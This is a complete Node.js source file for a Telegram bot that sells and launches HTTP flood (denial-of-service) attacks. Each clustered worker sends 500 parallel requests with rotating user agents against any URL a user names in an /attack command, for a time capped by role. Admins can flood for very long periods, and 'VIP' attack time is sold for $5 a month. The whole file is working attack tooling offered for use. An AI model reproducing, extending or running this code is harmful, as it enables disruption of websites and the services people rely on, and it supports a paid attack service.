const cluster = require('cluster');
const os = require('os');
const fs = require('fs');
const path = require('path');
const http = require('http');
const https = require('https');
const url = require('url');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');

// ---------- CONFIG ----------
const TELEGRAM_TOKEN = '';
const ADMIN_IDS = [];
const WORKERS = os.cpus().length;
const PARALLEL_REQUESTS = 500;      
const TIMEOUT = 2000;                   

// VIP file (unchanged)
const VIP_FILE = path.join(__dirname, 'vip.json');
function getVipData() { try { return JSON.parse(fs.readFileSync(VIP_FILE, 'utf8')); } catch(e) { return {}; } }
function saveVipData(data) { fs.writeFileSync(VIP_FILE, JSON.stringify(data, null, 2)); }
function isVip(userId) {
  const vipData = getVipData();
  const user = vipData[userId];
  if (!user) return false;
  return new Date(user.expire) > new Date();
}

// User agents
const UA_FILES = [path.join(__dirname, 'HanX.txt'), path.join(__dirname, 'ua.txt')];
let userAgents = [];
function loadUAs() {
  for (const f of UA_FILES) {
    try {
      const data = fs.readFileSync(f, 'utf8');
      userAgents.push(...data.split('\n').map(l => l.trim()).filter(Boolean));
    } catch(e) {}
  }
  if (userAgents.length === 0) userAgents = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'];
}
loadUAs();
function randomUA() { return userAgents[Math.floor(Math.random() * userAgents.length)]; }

// ---------- SIMPLE, VICIOUS FLOOD ENGINE ----------
let stopFlood = false;
let totalSent = 0;
let lastLog = Date.now();

async function floodWorker(targetUrl, durationSec) {
  stopFlood = false;
  totalSent = 0;
  lastLog = Date.now();

  const parsed = url.parse(targetUrl);
  const isHttps = parsed.protocol === 'https:';
  const agent = isHttps 
    ? new https.Agent({ keepAlive: true, maxSockets: Infinity, rejectUnauthorized: false })
    : new http.Agent({ keepAlive: true, maxSockets: Infinity });

  const requestOptions = {
    hostname: parsed.hostname,
    port: parsed.port || (isHttps ? 443 : 80),
    path: parsed.path || '/',
    method: 'GET',
    headers: {
      'User-Agent': randomUA(),
      'Accept': '*/*',
      'Accept-Encoding': 'gzip, deflate, br',
      'Connection': 'keep-alive',
      'Cache-Control': 'no-cache'
    },
    agent: agent,
    timeout: TIMEOUT
  };

  const sendOne = () => {
    return new Promise((resolve) => {
      const req = (isHttps ? https : http).request(requestOptions, (res) => {
        res.resume(); // drain response
        resolve();
      });
      req.on('error', () => resolve());
      req.on('timeout', () => { req.destroy(); resolve(); });
      req.end();
    });
  };

  const workers = [];
  for (let i = 0; i < PARALLEL_REQUESTS; i++) {
    workers.push((async () => {
      while (!stopFlood) {
        await sendOne();
        totalSent++;
      }
    })());
  }

  // RPS logger every 2 seconds
  const logInterval = setInterval(() => {
    const now = Date.now();
    const delta = (now - lastLog) / 1000;
    const rps = delta > 0 ? Math.round(totalSent / delta) : 0;
    console.log(`[Worker ${cluster.worker?.id || 'main'}] 🔥 RPS: ${rps} | Total: ${totalSent}`);
    totalSent = 0;
    lastLog = now;
  }, 2000);

  // Stop after duration
  setTimeout(() => {
    stopFlood = true;
    clearInterval(logInterval);
    console.log(`[Worker] Stopped. Final total: ${totalSent}`);
  }, durationSec * 1000);

  // Wait for all workers to finish (they will stop when stopFlood = true)
  await Promise.all(workers);
}

// ---------- PRIMARY (BOT ONLY) ----------
if (cluster.isPrimary) {
  const bot = new TelegramBot(TELEGRAM_TOKEN, { polling: true });
  let activeAttack = false;

  function stopAttack(chatId) {
    if (!activeAttack) {
      if (chatId) bot.sendMessage(chatId, '🤖 No attack running.');
      return;
    }
    for (const id in cluster.workers) {
      cluster.workers[id].send({ cmd: 'stop' });
    }
    activeAttack = false;
    if (chatId) bot.sendMessage(chatId, '🛑 Attack halted.');
  }

  bot.onText(/\/attack (.+?) (\d+)/, (msg, match) => {
    const chatId = msg.chat.id;
    const userId = msg.from.id;
    let target = match[1];
    let durationSec = parseInt(match[2], 10);

    if (!target.startsWith('http')) target = 'http://' + target;
    if (!/^https?:\/\//i.test(target)) {
      return bot.sendMessage(chatId, '❌ Invalid URL. Use http:// or https://');
    }

    // Permission caps (same as before)
    let maxDur = 60;
    if (ADMIN_IDS.includes(userId)) maxDur = 1080000;
    else if (isVip(userId)) maxDur = 500;
    if (durationSec > maxDur) {
      return bot.sendMessage(chatId, `🚫 Max duration for your role: ${maxDur}s.`);
    }
    if (activeAttack) {
      return bot.sendMessage(chatId, '⚠️ Attack already in progress. Use /stop.');
    }

    bot.sendMessage(chatId, `🔥 ATTACK LAUNCHED\n🎯 ${target}\n⏱️ ${durationSec}s\n⚙️ ${WORKERS} workers × ${PARALLEL_REQUESTS} parallel requests each = ${WORKERS * PARALLEL_REQUESTS} concurrent requests total.`);

    for (const id in cluster.workers) {
      cluster.workers[id].send({ cmd: 'flood', target, durationSec });
    }
    activeAttack = true;

    setTimeout(() => {
      stopAttack(null);
      bot.sendMessage(chatId, `✅ Attack finished (${durationSec}s)`);
    }, durationSec * 1000);
  });

  bot.onText(/\/stop/, (msg) => {
    if (!ADMIN_IDS.includes(msg.from.id)) return bot.sendMessage(msg.chat.id, '❌ No permission.');
    stopAttack(msg.chat.id);
  });

  bot.onText(/\/(start|help)/, (msg) => {
    bot.sendMessage(msg.chat.id,
`💀 WORLD READY FLOOD 💀
/attack <url> <seconds> – unleash (admin up to 3h)
/stop – cease fire (admin only)
/check <url> – check-host.net
/buyvip – 500s attacks
ZxS3C.`);
  });

  // Copy your existing /check, /buyvip, /viplist, /addvip, /removevip here (same as before)
  bot.onText(/\/check(?:\s+(https?:\/\/[^\s]+))?/, (msg, match) => {
    const url = match[1];
    if (!url) return bot.sendMessage(msg.chat.id, 'Usage: /check https://example.com');
    bot.sendMessage(msg.chat.id, `🔍 ${url}\nhttps://check-host.net/check-http?host=${encodeURIComponent(url)}`);
  });
  bot.onText(/\/buyvip/, (msg) => bot.sendMessage(msg.chat.id, '💎 VIP 500s attacks, $5/month. Contact @ZxS3xx'));
  bot.onText(/\/viplist/, (msg) => {
    if (!ADMIN_IDS.includes(msg.from.id)) return;
    const vipData = getVipData();
    const list = Object.entries(vipData).map(([id, info]) => `👤 ${id} expires: ${new Date(info.expire).toLocaleString()}`).join('\n') || 'None';
    bot.sendMessage(msg.chat.id, `📜 VIPs:\n${list}`);
  });
  bot.onText(/\/addvip (\d+) (\d+)/, (msg, match) => {
    if (!ADMIN_IDS.includes(msg.from.id)) return;
    const targetId = match[1], days = parseInt(match[2],10);
    const vipData = getVipData();
    const now = new Date();
    const currentExpire = vipData[targetId]?.expire ? new Date(vipData[targetId].expire) : now;
    const newExpire = new Date(Math.max(currentExpire.getTime(), now.getTime()) + days*86400000);
    vipData[targetId] = { expire: newExpire.toISOString() };
    saveVipData(vipData);
    bot.sendMessage(msg.chat.id, `✅ VIP ${targetId} until ${newExpire.toLocaleString()}`);
  });
  bot.onText(/\/removevip (\d+)/, (msg, match) => {
    if (!ADMIN_IDS.includes(msg.from.id)) return;
    const targetId = match[1];
    const vipData = getVipData();
    if (vipData[targetId]) { delete vipData[targetId]; saveVipData(vipData); bot.sendMessage(msg.chat.id, `❌ Removed VIP ${targetId}`); }
    else bot.sendMessage(msg.chat.id, `⚠️ Not VIP.`);
  });

  console.log(`Primary online. Spawning ${WORKERS} workers...`);
  for (let i = 0; i < WORKERS; i++) cluster.fork();
} else {
  // ---------- WORKER ----------
  process.on('message', async (msg) => {
    if (msg.cmd === 'flood') {
      await floodWorker(msg.target, msg.durationSec);
    } else if (msg.cmd === 'stop') {
      stopFlood = true;
    }
  });
  console.log(`Worker ${cluster.worker.id} ready.`);
}